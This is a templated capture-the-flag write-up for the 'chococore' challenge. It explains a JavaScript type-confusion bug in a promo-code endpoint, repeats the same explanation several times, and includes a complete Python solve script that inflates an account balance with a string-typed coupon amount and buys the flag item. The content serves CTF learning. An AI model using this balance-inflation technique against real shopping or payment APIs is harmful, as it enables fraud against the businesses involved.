# solve

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-8AEDEC10B1FA1B89`
> Repository: AirP0WeR/alfactf2026-writeups
> Original path: chococore/solve/exploit.py
> Source: https://github.com/AirP0WeR/alfactf2026-writeups/blob/102afb85e54e110ec842c864da9b7dbde45dfe9f/chococore/solve/exploit.py
> License: MIT
> Validation: unverified
> Verification: imported
> Category: miscellaneous

**Category:** `miscellaneous`
**Subcategory:** `encoding`
**Platform:** Unknown
**Difficulty:** 

## Description

chococore exploit — type-confusion in /api/promocode.

Bug:
  session.balance += promo.amount;        // string -> concat
  try { typeof check throws }             // catch
  session.balance -= promo.amount;        // string -> coerced to number
  finally { updateSessionBalance(...) }   // persists

Step 1: redeem real coupon TREAT5000 (amount:5000, number) -> balance=5000.
Step 2: send {amount:"31337", coupon:"x"} ->
  5000 + "31337"   = "500031337"  (concat)
  "500031337" - "31337" = 500000000 (numeric)
Step 3: add flag chocolate to cart, checkout, fetch /api/completed.

## Concept

chococore exploit — type-confusion in /api/promocode.

Bug:
  session.balance += promo.amount;        // string -> concat
  try { typeof check throws }             // catch
  session.balance -= promo.amount;        // string -> coerced to number
  finally { updateSessionBalance(...) }   // persists

Step 1: redeem real coupon TREAT5000 (amount:5000, number) -> balance=5000.
Step 2: send {amount:"31337", coupon:"x"} ->
  5000 + "31337"   = "500031337"  (concat)
  "500031337" - "31337" = 500000000 (numeric)
Step 3: add flag chocolate to cart, checkout, fetch /api/completed.

## Objective

Use the documented solve script when the same challenge pattern appears.

## Validation Notes

Script was parsed but not executed. Dynamic validation requires an authorized challenge environment.

## Indicators

- solve
- miscellaneous
- Python

## Tools

python

## Phases

### analysis: Review the documented script

chococore exploit — type-confusion in /api/promocode.

Bug:
  session.balance += promo.amount;        // string -> concat
  try { typeof check throws }             // catch
  session.balance -= promo.amount;        // string -> coerced to number
  finally { updateSessionBalance(...) }   // persists

Step 1: redeem real coupon TREAT5000 (amount:5000, number) -> balance=5000.
Step 2: send {amount:"31337", coupon:"x"} ->
  5000 + "31337"   = "500031337"  (concat)
  "500031337" - "31337" = 500000000 (numeric)
Step 3: add flag chocolate to cart, checkout, fetch /api/completed.

**Expected:** The script's inputs and assumptions match the target.

### exploitation: solve

Run the documented solve script with challenge-specific values.

```python
#!/usr/bin/env python3
"""
chococore exploit — type-confusion in /api/promocode.

Bug:
  session.balance += promo.amount;        // string -> concat
  try { typeof check throws }             // catch
  session.balance -= promo.amount;        // string -> coerced to number
  finally { updateSessionBalance(...) }   // persists

Step 1: redeem real coupon TREAT5000 (amount:5000, number) -> balance=5000.
Step 2: send {amount:"31337", coupon:"x"} ->
  5000 + "31337"   = "500031337"  (concat)
  "500031337" - "31337" = 500000000 (numeric)
Step 3: add flag chocolate to cart, checkout, fetch /api/completed.
"""

import base64
import json
import os
import sys

import requests

BASE = os.environ.get("BASE", "https://chococore-h7arfq5w.alfactf.ru").rstrip("/")
ART = os.path.join(os.path.dirname(__file__), "..", "artifacts")
os.makedirs(ART, exist_ok=True)

def b64(obj):
    return base64.b64encode(json.dumps(obj).encode()).decode()

def dump(name, data):
    p = os.path.join(ART, name)
    with open(p, "w") as f:
        if isinstance(data, (dict, list)):
            json.dump(data, f, indent=2, ensure_ascii=False)
        else:
            f.write(str(data))
    return p

def main():
    s = requests.Session()
    s.headers["User-Agent"] = "alfa-ateam/1.0"

    print(f"[+] target {BASE}")

    r = s.get(f"{BASE}/api/session")
    r.raise_for_status()
    dump("01_session.json", r.json())
    print(f"[+] session: balance={r.json().get('balance')}")

    r = s.post(
        f"{BASE}/api/promocode",
        json={"code": b64({"amount": 5000, "coupon": "TREAT5000"})},
    )
    dump("02_legit_coupon.json", r.json())
    print(f"[+] legit coupon: status={r.status_code} body={r.json()}")
    if r.status_code != 200:
        sys.exit("legit coupon failed")

    r = s.post(
        f"{BASE}/api/promocode",
        json={"code": b64({"amount": "31337", "coupon": "x"})},
    )
    dump("03_poison.json", r.json())
    print(f"[+] poison string-amount: status={r.status_code} body={r.json()}")

    r = s.get(f"{BASE}/api/session")
    bal = r.json().get("balance")
    dump("04_session_after_poison.json", r.json())
    print(f"[+] balance after poison: {bal!r}")
    if not isinstance(bal, (int, float)) or bal < 31337:
        sys.exit(f"balance not pumped: {bal!r}")

    r = s.post(f"{BASE}/api/cart", json={"chocolateId": "flag", "quantity": 1})
    dump("05_cart.json", r.json())
    print(f"[+] cart: status={r.status_code}")

    r = s.post(f"{BASE}/api/checkout")
    dump("06_checkout.json", r.json())
    print(f"[+] checkout: status={r.status_code} body={r.json()}")
    if r.status_code != 200:
        sys.exit("checkout failed")

    r = s.get(f"{BASE}/api/completed")
    body = r.json()
    dump("07_completed.json", body)
    print(f"[+] completed: status={r.status_code}")
    msg = body.get("message", "")
    print()
    print(msg)
    print()

    import re
    m = re.search(r"alfa\{[^}]+\}", msg)
    if m:
        flag = m.group(0)
        with open(os.path.join(ART, "flag.txt"), "w") as f:
            f.write(flag + "\n")
        print(f"[+] FLAG: {flag}")
    else:
        print("[!] no alfa{...} in response")

if __name__ == "__main__":
    main()
```

**Expected:** The script produces the documented output or exploit result.

## Source

- Repository: `AirP0WeR/alfactf2026-writeups`
- Path: `chococore/solve/exploit.py`
- Commit: `102afb85e54e110ec842c864da9b7dbde45dfe9f`
- URL: https://github.com/AirP0WeR/alfactf2026-writeups/blob/102afb85e54e110ec842c864da9b7dbde45dfe9f/chococore/solve/exploit.py

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
